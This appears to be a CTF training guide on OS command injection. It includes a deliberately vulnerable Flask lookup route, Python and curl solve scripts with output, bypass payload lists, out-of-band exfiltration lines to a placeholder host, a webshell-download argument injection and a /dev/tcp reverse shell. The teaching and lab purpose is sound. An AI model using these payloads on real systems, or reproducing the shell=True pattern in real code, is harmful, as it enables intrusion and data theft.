# OS Command Injection

> **Category:** Web · Server-side · **Difficulty:** Beginner → Intermediate · **Lab demo:** `solves/s20_cmdi.py` (verified ✔)
> **Related:** [21 SSTI](../../challenge-types/server-side-template-injection/README.md) · [15 SSRF](../../challenge-types/server-side-request-forgery/README.md)
> **Practice first:** exercise W20 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** User input is placed into a **shell command** (`system()`, `subprocess(..., shell=True)`, backticks, `exec()` in PHP/Node) without proper quoting, so shell metacharacters start new commands.
- **Objective:** Run commands such as `id`, `ls` and `cat flag.txt`, or get a reverse shell.
- **Concepts:** Shell grammar (separators, substitution, redirection), quoting, blind detection, filter bypasses.
- **Why organisers use it:** "Network diagnostics" features are a classic real-world source of RCE, and shell grammar offers many bypasses.
- **Difficulty:** Beginner (no filter) to Intermediate (character blacklists, blind).

## Recognition
- **Features:** ping/traceroute/nslookup/whois tools, "convert this file", "check this host", backup/archive generators, image/PDF converters with options.
- **Parameters:** `host=`, `ip=`, `domain=`, `cmd=`, `file=` in diagnostic pages.
- **Signals:** Output that looks like a Unix tool (`PING 8.8.8.8 (8.8.8.8)`, `127.0.0.1 localhost`); error messages from a shell (`sh: 1: …: not found`); a blacklist error naming characters (`character ';' not allowed`).

## Prerequisites
- **Essential: shell separators and substitution**

| Syntax | Meaning | Example |
|---|---|---|
| `;` | run next command | `x; id` |
| `&&` / `\|\|` | run if previous succeeded / failed | `x \|\| id` |
| `\|` | pipe | `x \| id` |
| `&` | background, then continue | `x & id` |
| **newline** (`%0a`) | new command line | `x%0aid` |
| `` `cmd` `` / `$(cmd)` | substitution inside the argument | `` x`id` `` |

- **Helpful:** Space bypasses `${IFS}`, `$IFS$9`, `<` redirection (`cat<flag.txt`), `{cat,flag.txt}` (bash brace); keyword bypasses `c''at`, `c\at`, `/bin/c?t`, `$(printf 'c\x61t')`; wildcard paths `/???/c?t /fl*`.
- **Advanced:** Blind detection (time with `sleep 5`; out-of-band with `curl http://R/$(whoami)` or `nslookup $(whoami).R`); argument injection (only option flags controllable: `--output`, `-o`, `tar --checkpoint-action=exec=`).

## Tools
| Tool | Use | Note |
|---|---|---|
| Burp Repeater / curl | Manual payloads; **URL-encode newlines** (`%0a`) | curl: `--data-urlencode $'host=x\nid'` |
| `response_analyzer.py` | Run a separator list, see which error or reflect | `-P cmdi.txt` |
| commix | Automated detection/exploitation | `commix -u 'http://t/lookup?host=x'` |
| Receiver (interactsh) | Blind out-of-band proof | `curl http://R/$(id\|base64 -w0)` |

### Scripts and automation
- **Separator probe list** (`cmdi.txt`; use with `response_analyzer.py "http://t/lookup?host=FUZZ" -P cmdi.txt`):
  ```text
  x;id
  x&&id
  x||id
  x|id
  x&id
  x`id`
  x$(id)
  x
  id
  x%0aid
  x;sleep${IFS}3
  ```
  (The blank-looking entry is a literal newline. `response_analyzer.py` URL-encodes it as `%0A`.)
- **Blind OOB:** `x%0acurl${IFS}http://R/$(id|base64${IFS}-w0)`

## Solving workflow
1. **Baseline:** a normal value and its output (`localhost` → `127.0.0.1 localhost`).
2. **Inject a separator plus a harmless command** with a recognisable output: `x; id`, `x && id`, `x | id`, `` x`id` ``, `x $(id)`, `x%0aid`. *Expect:* `uid=…` in the output, or an error naming a blocked character.
3. **If characters are blocked, map the blacklist** from the error messages and pick the separator it misses (newline is the most often forgotten).
4. **Confirm command execution:** `id`, `pwd`, `ls -la`.
5. **Find and read the flag:** `ls /`, `ls ..`, `find / -name 'flag*' 2>/dev/null`, `cat flag.txt`.
6. **Blind?** Use `sleep 5` (time oracle), then out-of-band exfil to a receiver.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"DNS Lookup tool. We block ; & | ` and $ so it's injection-proof."* Target: `http://localhost:5000/tools/lookup?host=`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/injection.py:lookup -->
_Vulnerable code: `challenges/web/scripts/lab/routes/injection.py`_

```python
@bp.get("/tools/lookup")
def lookup():
    host = request.args.get("host", "")
    for bad in (";", "&", "|", "`", "$"):
        if bad in host:
            return {"error": f"character {bad!r} not allowed"}, 400
    out = subprocess.run(f"getent hosts {host}", shell=True, capture_output=True,
                         text=True, timeout=5, cwd=LAB / "secret")
    return {"output": out.stdout + out.stderr}
```
<!-- END lab-source routes/injection.py:lookup -->

**Solve script:**
<!-- BEGIN demo-code s20 -->
_File: `challenges/web/scripts/lab/solves/s20_cmdi.py`_

```python
"""20 Command injection: ; & | ` $ are filtered, but a newline still separates commands."""
import requests
from common import BASE, step, show, find_flag, done

URL = f"{BASE}/tools/lookup"


def run(host):
    r = requests.get(URL, params={"host": host})
    return r.status_code, r.json()


step("Normal use")
show("localhost", run("localhost"))
step("Classic separators")
for p in ["x; id", "x && id", "x | id", "x `id`", "x $(id)"]:
    show(repr(p), run(p))
step("Newline (%0a) is not in the blacklist")
show("x\\nid", run("x\nid"))
code, body = run("x\nls")
show("x\\nls", body)
code, body = run("x\ncat flag.txt")
show("x\\ncat flag.txt", body)
done(find_flag(str(body)))
```
<!-- END demo-code s20 -->

**Actual output:**
<!-- BEGIN demo-output s20 -->
```text
$ python3 solves/s20_cmdi.py
[*] Normal use
    localhost: (200, {'output': '127.0.0.1       localhost\n'})
[*] Classic separators
    'x; id': (400, {'error': "character ';' not allowed"})
    'x && id': (400, {'error': "character '&' not allowed"})
    'x | id': (400, {'error': "character '|' not allowed"})
    'x `id`': (400, {'error': "character '`' not allowed"})
    'x $(id)': (400, {'error': "character '$' not allowed"})
[*] Newline (%0a) is not in the blacklist
    x\nid: (200, {'output': 'uid=0(root) gid=0(root) groups=0(root)\n'})
    x\nls: {'output': 'deser_flag.txt\nflag.txt\nssti_flag.txt\ntraversal_flag.txt\nxxe_flag.txt\n'}
    x\ncat flag.txt: {'output': 'FLAG{newline_is_a_command_separator}\n'}
[+] FLAG: FLAG{newline_is_a_command_separator}
```
<!-- END demo-output s20 -->

**Interpretation:** Each classic separator triggered the blacklist error. A **newline** wasn't in the list: the shell treats `getent hosts x` and `id` as two command lines. `id` → `uid=0(root)`, `ls` showed the working directory's files, `cat flag.txt` printed the flag.

**Why it works:** `shell=True` hands the whole string to `/bin/sh`, whose grammar has more separators than any short blacklist covers. The fix is `subprocess.run(["getent", "hosts", host])` (no shell, input as a single argument) plus validation of the hostname format.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s20 -->
_File: `challenges/web/scripts/lab/solves/s20_cmdi.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 20 Command injection from a Kali terminal: ; & | ` $ are blocked; a URL-encoded newline (%0a) separates commands.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/tools/lookup
curl -s "$U?host=x;id" | head -c 150; echo
curl -s "$U?host=x%0aid" | head -c 200; echo
curl -s "$U?host=x%0acat%20flag.txt" | tee /tmp/wk/w20; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w20 | head -1)"
```
<!-- END demo-kali s20 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s20 -->
```text
$ bash solves/s20_cmdi.sh
{"error":"character ';' not allowed"}

{"output":"uid=0(root) gid=0(root) groups=0(root)\n"}

{"output":"FLAG{newline_is_a_command_separator}\n"}

[+] FLAG: FLAG{newline_is_a_command_separator}
```
<!-- END demo-kali-output s20 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Raw newline not encoded:** type it as `%0a` in URLs, `\n` in Python strings, `$'\n'` in bash.
- **Output not shown** because only stdout of the first command is returned, or errors are suppressed. Redirect: `id 2>&1`, or write output into a web-accessible file.
- **Spaces filtered:** use `${IFS}` or `<`.
- **Wrong shell assumptions:** `/bin/sh` (dash) lacks bash-isms like `{a,b}`, `$'..'` and `<<<`.
- **Windows targets:** separators `&`, `|`, `||`; commands `whoami`, `type flag.txt`, `dir`.
- **Dead end:** all metacharacters rejected or escaped, and no argument injection possible. Likely `shell=False`; look elsewhere.

### Advanced techniques and variations
- **Argument injection** when input is a single argument but starts with `-`: `--help` reveals options; `tar` `--checkpoint=1 --checkpoint-action=exec=sh x.sh`; `curl -o /var/www/html/x.php http://R/x`; `find -exec`; git `--upload-pack`.
- **Filter-evasion building blocks:** `cat$IFS/fl*` · `/???/??t /fl??.txt` · `$(echo Y2F0IC9mbGFn|base64 -d)` · `c''a""t`.
- **Reverse shell** (lab or CTF host only): `bash -c 'bash -i >& /dev/tcp/R/4444 0>&1'`.

## Quick reference
| | |
|---|---|
| **Recognise** | ping/lookup/convert features; Unix-tool output; char blacklist errors |
| **First 3 actions** | `x;id` · map blocked chars from errors · try newline `%0a`, `$()`, backticks |
| **Tools** | Burp, response_analyzer.py + cmdi.txt, commix, interactsh |
| **Key payloads** | `x%0aid` · `x$(id)` · `` x`id` `` · `cat${IFS}flag.txt` · `x;sleep 5` |
| **Next steps** | `ls`, `find / -name 'flag*'`, `cat` |
| **Pitfalls** | encoding newlines, stderr, dash vs bash, spaces |
